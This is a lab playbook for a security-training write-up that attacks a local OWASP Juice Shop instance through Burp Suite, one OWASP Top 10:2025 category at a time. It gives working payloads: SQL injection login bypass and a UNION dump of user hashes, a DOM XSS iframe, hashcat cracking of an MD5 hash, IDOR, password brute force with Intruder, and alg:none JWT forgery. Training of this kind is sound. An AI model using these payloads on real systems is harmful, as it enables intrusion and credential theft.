# Burp Suite capture playbook — OWASP Top 10:2025 (Juice Shop v20.5.0)

Follow this in the **Parrot VM**. Each step says the exact request, what to do in Burp, and the
**filename** to save the screenshot as. Save every PNG into
`…/Owasp Juice Shop/screenshots/` with the name shown — `report.html` and `writeup.md` already
point at these names, so your Burp shots replace the current ones automatically.

> Tip: keep everything in **one Repeater tab per step** and screenshot the whole Burp window so
> both the **request** (left) and **response** (right) panes are visible.

## 0. Setup
1. Start the target in the VM: `docker run --rm -d -p 3000:3000 --name juice-shop bkimminich/juice-shop`
2. Burp → **Proxy → Intercept → Open Browser**. Browse `http://localhost:3000` in that browser.
3. Leave **Intercept off**; use **Proxy → HTTP history** to find requests, right-click → **Send to Repeater** (`Ctrl+R`).
4. Open the Score Board: `http://localhost:3000/#/score-board`. Screenshot at the end → **`scoreboard.png`**.

---

## A01 — Broken Access Control (IDOR)
1. Register/login a user; add a product to the basket.
2. In HTTP history find **`GET /rest/basket/<id>`** → Send to Repeater.
3. Change the id (`1`,`2`,`3`,…) → **Send**. Response shows another user's basket.
4. 📸 Repeater (request with changed id + response) → **`a01-basket-idor.png`**
5. Log in as admin (A05), browse `/#/administration` in the Burp browser → 📸 **`a01-admin-section.png`**

## A02 — Security Misconfiguration
1. Repeater: **`GET /ftp/`** → response is the directory listing → 📸 **`a02-ftp-listing.png`**
2. Repeater: **`GET /ftp/acquisitions.md`** → 📸 **`a02-confidential-doc.png`**

## A03 — Software Supply Chain Failures
1. Repeater: **`GET /ftp/package.json.bak%2500.md`** (Poison Null Byte) → leaks the dependency manifest → 📸 **`a03-packagejson-bak.png`**
2. In the browser, **Contact Us** (`/#/contact`): comment = a vulnerable library + version/CVE, set a rating, solve the CAPTCHA, **Submit** → 📸 **`a03-vulnerable-library-report.png`**

## A04 — Cryptographic Failures
1. From the UNION dump (A05.2) copy admin's hash `0192023a7bbd73250516f069df18b500`.
2. VM terminal: `echo 0192023a7bbd73250516f069df18b500 > h.txt && hashcat -m 0 -a 0 h.txt /usr/share/wordlists/rockyou.txt`
3. Result: `...b500:admin123` → 📸 (terminal) **`a04-md5-cracked.png`**

## A05 — Injection
**A05.1 SQLi login** — Intercept **`POST /rest/user/login`**; set `"email":"admin@juice-sh.op'--"`; Forward. You get a token. 📸 Repeater req+resp → **`a05-sqli-login.png`**
**A05.2 UNION dump** — Repeater:
```
GET /rest/products/search?q=qwert'))%20UNION%20SELECT%20id,email,password,'4','5','6','7','8','9','10'%20FROM%20Users--
```
Response = every user's email + MD5 hash. 📸 → **`a05-sqli-union-users.png`**
**A05.3 DOM XSS** — Browser search: `<iframe src="javascript:alert(\`xss\`)">` → alert fires. 📸 → **`a05-dom-xss.png`**

## A06 — Insecure Design
Browser: **Forgot Password** → `jim@juice-sh.op` → security answer **`Samuel`** → new password → submit. 📸 → **`a06-security-question-reset.png`**
(To show it in Burp: intercept **`POST /rest/user/reset-password`** and screenshot that request+response instead.)

## A07 — Authentication Failures (Intruder)
1. Send **`POST /rest/user/login`** (for `admin@juice-sh.op`) to **Intruder** (`Ctrl+I`).
2. **Positions**: Clear §, mark only the **password value** as the payload position (Sniper).
3. **Payloads**: a password list incl. `admin123`. **Start attack**.
4. Sort by **Length** / **Status** — `admin123` → 200 (token), the rest → 401; no lockout. 📸 Intruder results → **`a07-burp-intruder.png`**

## A08 — Software/Data Integrity (forged unsigned JWT)
1. Copy the `Authorization: Bearer <JWT>` from any logged-in request.
2. VM terminal: `jwt_tool <token> -X a -pc email -pv jwtn3d@juice-sh.op` → gives a forged `alg:none` token.
3. Repeater: **`GET /rest/user/whoami`** with `Authorization: Bearer <forged>` → **HTTP 200** (accepted). 📸 → **`a08-jwt-forged.png`**

## A09 — Security Logging & Alerting Failures
Repeater: **`GET /support/logs`** → public directory of log files. 📸 → **`a09-server-logs.png`**

## A10 — Mishandling of Exceptional Conditions
Repeater: **`GET /rest/products/search?q=test'))`** → **HTTP 500**, verbose `SQLITE_ERROR` + framework banner in the response pane. 📸 → **`a10-error-stacktrace.png`**

---

When done, re-open `report.html` — your Burp screenshots will be in place of the automated ones.
